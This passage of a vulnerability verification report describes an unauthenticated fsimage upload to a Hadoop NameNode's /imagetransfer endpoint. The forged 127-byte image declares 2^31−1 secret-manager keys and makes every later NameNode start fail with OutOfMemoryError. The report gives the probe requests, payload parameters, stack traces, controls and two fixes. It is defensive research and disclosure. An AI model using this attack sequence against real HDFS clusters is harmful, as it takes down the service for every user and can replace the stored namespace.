| P2 `PUT …?txid=1&storageInfo=<SI>&File-Length=1` | `409 Rejecting a fsimage due to small time delta and txnid delta. Time since previous checkpoint is 69 expecting at least 2700 txnid delta since previous checkpoint is -10 expecting at least 1000000` → G = 1 − (−10) = **11** = golden G; **T = 1,000,011** | met |
| GET `?getimage=1&txid=latest` | `200 OK`, 650 B, sha256 `3652b90e…` = `fsimage_11` byte for byte | met |
| R0 listing after P1/P2/GET | unchanged (L2 = L1) | met |

The NN logs each P1 as a WARN `PutImage failed … This namenode has storage info …` and each P2 as an INFO "Rejecting a fsimage …"
(`logs/<run>/s0/nn-servlet-lines.txt`). Probe 6/6 OK over the 60 s baseline in all 28 runs.

### 3.3 Upload (P3) and the name directory

Payloads were built per run from the downloaded image with `--ns-from` (so `NS_INFO` carries the real namespace id,
generation stamps and block ids): P-T **127 B** (the §2.5 example is 96 B without `--ns-from`; same sections), sha256
`005971b7…`, `ImgCheck` `SECRET_MANAGER off 51 len 13: currentId: 0 tokenSequenceNumber: 0 numKeys: 2147483647 numTokens: 0`;
P-CS 123 B (`numKeys: 0`); P-CW 687 B (the real sections + an appended `NS_INFO` with `transactionId` 1000011); P-NPE 107 B (no
`INODE`); P-CM 124 B (`CACHE_MANAGER … numPools: 2147483647`); P-HS 127 B (`numKeys: 1073741823`). Every payload's and every
installed file's `ImgCheck` output: `logs/<run>/atk/imgcheck-*.txt`.

- **Accepted PUT (T, CS, CW, I1, I1-CW, I2-CW, A-*; 21 runs):** P3 → `HTTP/1.1 200 OK`, empty body. L2 = L1 +
  `fsimage_0000000000001000011` (sha256 = payload) + `fsimage_0000000000001000011.md5` (`<md5> *fsimage_…`), no `.ckpt`,
  **nothing removed or changed** (21/21; O6 never fired). NN log: "Downloaded file fsimage.ckpt_0000000000001000011 size 127
  bytes." and "Going to retain 2 images with txid >= 11" (as pre-registered; 3.4.2 prints no "Purging logs older than" line at
  this level — the listing is the evidence that nothing was purged).
- **The running NN does not parse the upload:** after P3 the NN stayed up and served the victim probe 6/6 OK over the 60 s
  hold in all 27 runs with a P3 (including CR and I2).
- **CR (3 runs):** P3 with `storageInfo` ending `CID-u3x` → `403 This namenode has storage info …CID-u34 but the secondary
  expected …CID-u3x`; L2 = L1, no `.ckpt`.
- **I2 (3 runs):** P3 → `HTTP/1.1 410 PutImage failed. java.io.IOException: Uploaded image fsimage.ckpt_0000000000001000011
  rejected: SECRET_MANAGER declares 2147483647 entries in 13 bytes`; L2 = L1 (no `fsimage_T`, no `.md5`, no `.ckpt`).

### 3.4 Starts after the upload (all 72 starts of the 24 runs with starts; `logs/summary.tsv`)

| Arm | Runs × starts | Outcome per start (n/N) | Start → end | Key log lines | O-row |
|---|---|---|---|---|---|
| **T-2G** (2 GiB) | 3 × 3 | **9/9 `java.lang.OutOfMemoryError: Requested array size exceeds VM limit`**, exit 1 | 3.2–3.3 s | one "Planning to load image: FSImageFile(file=…/fsimage_0000000000001000011, cpktTxId=0000000000001000011)", no "Failed to load image from", no attempt at `fsimage_11`; "Failed to start namenode." + stack `ArrayList.<init>(ArrayList.java:153)` ← `Lists.newArrayListWithCapacity(Lists.java:131)` ← **`FSImageFormatProtobuf$Loader.loadSecretManagerSection(FSImageFormatProtobuf.java:536)`** ← `loadInternal(:473)` ← `load(:247)` ← `FSImageFormat$LoaderDelegator.load(FSImageFormat.java:228)` ← `FSImage.loadFSImage(FSImage.java:967)` ← `(:951)` ← `loadFSImageFile(:810)` ← `loadFSImage(:741)` ← `recoverTransitionRead(:339)` ← `FSNamesystem.loadFSImage(FSNamesystem.java:1275)` ← `loadFromDisk(:834)` ← `NameNode.loadNamesystem(NameNode.java:817)` ← `initialize(:904)` ← `<init>` ← `createNameNode(:1906)` ← `main(:1971)` (exactly the predicted frames); "Exiting with status 1: java.lang.OutOfMemoryError: Requested array size exceeds VM limit"; `SHUTDOWN_MSG` | **O1** |
| **T-def** (JVM default, 30.0 GiB) | 3 × 3 | **9/9 the same OOM**, exit 1 | 4.4–5.4 s | identical stack, lines and exit | **O1** |
| CR (refused upload) | 3 × 3 | 9/9 ready, "Loaded image for txid 11", `keep.bin` matches, fsck HEALTHY (1 block) | ready 5.1–5.2 s | no OOM | control met |
| CS (truthful count) | 3 × 3 | 9/9 ready, "Loaded image for txid 1000011", **`hdfs dfs -ls /` empty** (DN stopped before s1) | ready 5.3–5.4 s | no OOM | control met; namespace replaced (owner note) |
| CW (well-formed upload) | 3 × 3 | 9/9 ready, "Loaded image for txid 1000011", `keep.bin` matches, fsck HEALTHY | ready 5.2–5.3 s | no OOM | control met |
| **I1** (bounded pre-allocation) | 3 × 3 | **9/9 no OOM**; "Failed to load image from FSImageFile(file=…fsimage_0000000000001000011…)" + `java.io.IOException: SECRET_MANAGER section truncated: 0 of 2147483647 entries` at `loadSecretManagerSection(FSImageFormatProtobuf.java:544)`, then "Failed to load FSImage file, see error(s) above", "Exiting with status 1", exit 1; **no attempt at `fsimage_11`** | 2.1–2.3 s | as predicted (removes the OOM, not the outage) | V4 (OOM removed) |
| I1-CW | 1 × 3 | 3/3 ready at txid 1000011, `keep.bin` matches, fsck HEALTHY | 5.2 s | the bound does not stop a valid image | met |
| **I2** (validate on upload) | 3 × 3 | P3 410 (3.3); **9/9 ready** with "Loaded image for txid 11", `keep.bin` matches, fsck HEALTHY | 5.1–5.3 s | removes the OOM and the outage | V4 (both removed) |
| I2-CW | 1 × 3 | P3 200; 3/3 ready at txid 1000011, `keep.bin` matches, fsck HEALTHY | 5.1–5.2 s | a valid upload is still accepted | met |
| A-NPE (F2) | 1 × 1 | no OOM: `NullPointerException` at `ConcurrentHashMap.get` ← `containsKey` ← `StartupProgress.lazyInitStep(StartupProgress.java:282)` ← `endStep(:128)` ← `loadInternal(FSImageFormatProtobuf.java:470)`, logged as "Failed to load image from …fsimage_0000000000001000011", exit 1, no attempt at `fsimage_11` | 2.3 s | F2 confirmed (and F1 again) | met |
| A-CM (optional) | 1 × 3 | 3/3 `OutOfMemoryError: Requested array size exceeds VM limit` at **`loadCacheManagerSection(FSImageFormatProtobuf.java:557)`** ← `loadInternal(:480)`, exit 1 | 3.3 s | second site confirmed | met |
| A-HS-2G (optional, labelled) | 1 × 3 | 3/3 **`OutOfMemoryError: Java heap space`** at `:536`, preceded in `gc.log` by `Full GC (Allocation Failure)` ×2 (old 44 MB), exit 1 | 2.9 s | as predicted | met |
| A-HS-8G (optional) | 1 × 1 | no OOM: the 4 GiB array was allocated (heap used at exit 4,609 MB), the loop added 2³⁰ `null`s (start lasted 25.4 s), then `NullPointerException` at `DelegationTokenSecretManager.loadSecretManagerState(DelegationTokenSecretManager.java:202)` ← `FSNamesystem.loadSecretManagerState(:6454)` ← `loadSecretManagerSection(:549)`, "Failed to load image from", exit 1, no fallback | 25.4 s | as predicted (boundary between 2 and 8 GiB, not searched) | met |

**Baseline and recovery.** Every run's baseline start s0 was ready in 5.2–6.6 s with "Loaded image for txid 11". Recovery
(T ×6, I1 ×3, A-NPE, A-CM, A-HS ×2; 13/13): after `rm fsimage_0000000000001000011{,.md5}` the start was ready in 4.8–6.5 s,
"Loaded image for txid 11", `keep.bin` sha256 = golden, `hdfs fsck /` HEALTHY with 1 block. No start reached the 300 s
deadline (O7 never), no start fell back to `fsimage_11` (O5 never).

**Victim probe** (`logs/<run>/probe.log`, every 10 s as `victim`): 6/6 OK at baseline and 6/6 OK during the 60 s hold after
the upload in every run; in T/I1/A-* runs every probe from the operator stop to the recovery start failed (the NameNode did
not come up at any of the starts), then OK again after recovery (run totals 13–16 OK of 16–21).

### 3.5 Measurement (V3) and initiating failure (V5)

- **Declared vs sent.** The installed `fsimage_T` parsed by Hadoop's own classes (`ImgCheck`): `numKeys` = 2,147,483,647 in a
  13-byte section of a **127-byte** file (`File-Length=127`; plus the request headers). Requested: `Object[2147483647]`
  = 8 GiB + 16 B; the VM refuses any array longer than 2,147,483,645 elements before any heap check. No counter (K) exists.
- **Heap at failure** (`gc.log` exit printout; `logs/summary.tsv` column `heapMB_at_exit`): T-2G 376–395 MB used of 2 GiB,
  T-def 503–547 MB of 30 GiB — a NameNode that has just started (mostly young-generation startup garbage; old generation
  ≈ 14 MB after the start-up `Full GC (Metadata GC Threshold)`). The refused allocation triggers **no** GC: the only GCs in a
  failing start are the JVM's start-up `Metadata GC Threshold` pair (also in every normal start), plus at 30 GiB one young
  `GC (Allocation Failure)` during NameNode init at ≈ 2.3 s (the heap-sized GSets, e.g. a 256 MiB `BlocksMap` table), before
  the image load. (§2.8 said "no GC before the OOM"; the reading is "no GC caused by the request".)
- **Dumps** (`HeapDumpOnOutOfMemoryError`; start 1 of each OOM run analysed, then all deleted — 24 dumps, 0.08–1.27 GB,
  listed in [`logs/deleted-dumps.txt`](logs/deleted-dumps.txt)): `hprof-oome.py` finds the thrower's trace starting
  `OutOfMemoryError.<init>` ← `ArrayList.<init>(ArrayList.java:153)` ← `Lists.newArrayListWithCapacity(Lists.java:131)` ←
  `loadSecretManagerSection(FSImageFormatProtobuf.java:536)` … ← `NameNode.main(NameNode.java:1971)` (thread `main`) in 6/6 T
  runs (A-CM: `loadCacheManagerSection:557`). `hprof-arrays.py`: 395–404 MB of objects at 2 GiB, 497–523 MB at 30 GiB
  (the dump includes unreachable start-up garbage); the largest arrays are the NameNode's own heap-sized GSet tables
  (`LightWeightGSet$LinkedElement[4194304]` = 16 MiB at 2 GiB; `[67108864]` = 256 MiB at 30 GiB); **no array from the image**
  (the 8 GiB array was never created). Per-run files: `logs/<run>/s1/hprof-oome.txt`, `hprof-arrays.txt`.
- **Exit:** `exit=1` (the scope's recorded JVM status) and "Exiting with status 1: java.lang.OutOfMemoryError: Requested
  array size exceeds VM limit" + `SHUTDOWN_MSG` in 18/18 T starts.

### 3.6 V1–V7

| | Requirement | Evidence | Met |
|---|---|---|---|
| V1 | endpoint ≥ 3 runs from clean starts | T-2G 3 runs × 3 starts = **9/9**; T-def **9/9** (owner rule "every restart fails, 3/3": 3/3 runs and 3/3 starts per run at each budget) | yes |
| V2 | matched controls ≥ 3 runs, no endpoint | CR 9/9, CS 9/9, CW 9/9 starts succeed, 0 OOM (same build, 2 GiB, golden, procedure) | yes |
| V3 | U measured independently of K | declared count read from the installed file with Hadoop's parser (2³¹ − 1 in 13 B of a 127-B upload); heap at failure from `gc.log` and dumps; no counter exists | yes |
| V4 | intervention removes the endpoint ≥ 3 runs | I1 (bounded pre-allocation): 0/9 OOM, but 9/9 starts still fail (IOException; F1); I2 (validate on upload): 0/9 OOM and 9/9 starts succeed; I1-CW/I2-CW 3/3 valid images still load | yes |
| V5 | initiating failure | first error with its thread and stack in `nn.out` of all 18 T starts; the dump's thrower trace (thread `main`); `exit` 1; `gc.log` per start | yes |
| V6 | default constraints | every setting shipped default (bring-up only); no capacity control on D1 | yes |
| V7 | acceptable budget | 2 GiB (standing rule) and the shipped JVM default 30.0 GiB; the VM-limit flavour does not depend on the heap | yes |

**Deviations from the design:** none in the method. Readings that differ in detail from a prediction, none affecting a
verdict criterion: the payload is 127 B, not 96 B (`--ns-from`, §3.3); "Purging logs older than" is not printed (the listing
shows nothing purged); start-up GCs exist but none is caused by the request (§3.5); the dump holds ≈ 0.4–0.5 GB including
unreachable start-up garbage rather than the predicted 30–150 MB baseline (old generation ≈ 14 MB). Harness:
[`harness/`](harness/) (`run.sh`, `lib.sh`, `golden.sh`, `batch.sh`, `spec-t2g1.txt`, `spec-main.txt`, `mkdiag.sh` + `i1/`,
`i2/`, `mkimage.py`, `ImgCheck.java`, `summarize.py`, `excerpt.sh`, `hprof-oome.py`, `hprof-arrays.py`, `mkconf.sh`). Logs:
[`logs/`](logs/) (per run: `run.log`, `probe.log`, `L1.txt`, `L2.txt`, `getconf.txt`, `atk/` with every request's headers and
`attack.log`, per start `nn-excerpt.txt`, `exit`, `limits.txt`, `gc.log`, listings; `summary.tsv`, `batch.log`, `golden/`).
Raw logs on pc85: `/mydata/jingsong-oom/U34/runs/<run>/` (24 MB, no data copies, no dumps).

## 4. Conclusion (stage 2)

**Verdict: true positive.** Status **`verified-OOM · deployment`** (unprotected accumulation, amplification of one declared
count; endpoint: a single allocation refused by the VM, `Requested array size exceeds VM limit`, which counts as an OOM
endpoint, owner 2026-12-06). Owner rule for this case met: at 2 GiB and at the shipped JVM-default heap (30.0 GiB), 3/3 runs,
each with **all 3 starts after the upload failing with the OOM at `FSImageFormatProtobuf.java:536` and exit 1 (9/9 per
budget, 18/18)**, each run's baseline start and recovery start succeeding.

**Reason.** Under the default `simple` auth, an unauthenticated `curl` client learned the NameNode's storage info from one
403 reason phrase and its last checkpoint txid from one 409, then PUT a 127-byte image as `fsimage_<G + 10⁶>` to
`/imagetransfer`: HTTP 200, installed with a matching `.md5`, nothing purged, and the running NameNode kept serving. At the
next start the NameNode loads only the newest image; the protobuf loader sizes an `ArrayList` from the `SECRET_MANAGER`
header's `numKeys` = 2³¹ − 1 before reading any key, the JVM refuses the 8 GiB array, the `OutOfMemoryError` escapes the
image loop and `NameNode.main` exits with status 1 — at every start, at any heap, until an operator deletes the two files.
Matched controls (refused upload, truthful count, well-formed upload; 27 starts) never OOM. Bounding the pre-allocation (I1)
removes the OOM in 9/9 starts; validating declared counts at upload (I2) removes the OOM and the outage in 9/9 and still
accepts a valid upload. The same pattern OOMs at the `CACHE_MANAGER` site (`:557`, 3/3); with 2³⁰ − 1 keys it is
`Java heap space` at 2 GiB (3/3), while at 8 GiB the 4 GiB array fits and the start fails with an NPE instead.

**Root cause:** (a) the image loader allocates from section-header counts that nothing checks against the section's length
(`FSImageFormatProtobuf.java:536`, `:538`, `:557`, `:559`); (b) under `simple` auth the image-upload servlet accepts any client
that reads one 403 (the requestor check is secure-mode only, `ImageServlet.java:233`), and installs the bytes without parsing
them; (c) the loader never falls back to an older image (F1), so one bad newest image stops every start. Interpretation:
suspected implementation defect (count before data), reachable through the documented-insecure `simple` mode.

**Result (`_INDEX.md` style, proposed):** pc85, defaults (`simple` auth): an unauthenticated client reads the storage info
from one 403 reason phrase and G from one 409, then PUTs a 127-B fsimage (`SECRET_MANAGER` `numKeys` = 2³¹ − 1) as
`fsimage_<G+10⁶>` to `/imagetransfer` (200, installed, nothing purged, NN keeps serving) → every later NameNode start fails
with `OutOfMemoryError: Requested array size exceeds VM limit` at `FSImageFormatProtobuf.java:536` and exit 1, 9/9 starts at
2 GiB and 9/9 at the JVM-default 30.0 GiB (3 runs × 3 starts each; no fallback to the older image); recovery by deleting
the file 13/13; controls CR/CS/CW 0/27 OOM; I1 (bounded pre-allocation) 0/9 OOM but 9/9 starts still fail (F1), I2
(validate counts on upload) 0/9 OOM and 9/9 starts OK; also `CACHE_MANAGER` `:557` 3/3, `Java heap space` at 2 GiB with 2³⁰−1
keys 3/3; amendments A1–A3 (stage 2 2026-12-07/08)

**Owner notes** (A1 items 1, 4; recorded, not tested further, not filed as candidates):
1. **The outage does not depend on the OOM (F1 confirmed).** I1 (9/9), A-NPE and A-HS-8G show that any malformed newest image
   stops every start without an OOM, and no start ever tried the older `fsimage_11`. The OOM is how this payload fails;
   the verdict rests on the T arms of the unmodified build (A1 item 1). Only I2 (reject at upload) removes the outage.
2. **The upload replaces the namespace.** CS: a forged image with a truthful count loaded at 9/9 starts with an empty root;
   CW: a re-labelled copy of the real namespace was accepted as the newest image. An integrity finding, not an OOM.
3. **Not tested:** a second accepted upload (could make the planted images the retention floor and purge the real image and
   edits, §2.1 A.5); the stale concurrency entry left by a refused upload, which can block checkpoint uploads (§2.10); the
   `IMAGE_ROLLBACK` variant; HA and the SecondaryNameNode (§2.10).
4. **Disclosure:** the 403 reason phrase carries the full storage info, and the 409 carries the txid delta; both also appear
   in the NameNode log (WARN/INFO) — an operator could see the probe beforehand.
5. **Network position:** the attacker ran on pc85 against the FQDN (A1 item 6); a run from a second host is left to stage
   3-b (the servlet listens on `0.0.0.0:9870`). Stage 3-b level expected: **unauthenticated client**; blast radius: the
   NameNode cannot start, so every HDFS user and every DataNode loses service until an operator deletes the file.
6. **Heap boundary of the `Java heap space` flavour** (2³⁰ − 1 keys): OOM at 2 GiB, none at 8 GiB; not searched (optional arm,
   §2.4 predicted ≈ 6.0–6.5 GiB). The VM-limit flavour of the T arms has no heap boundary.
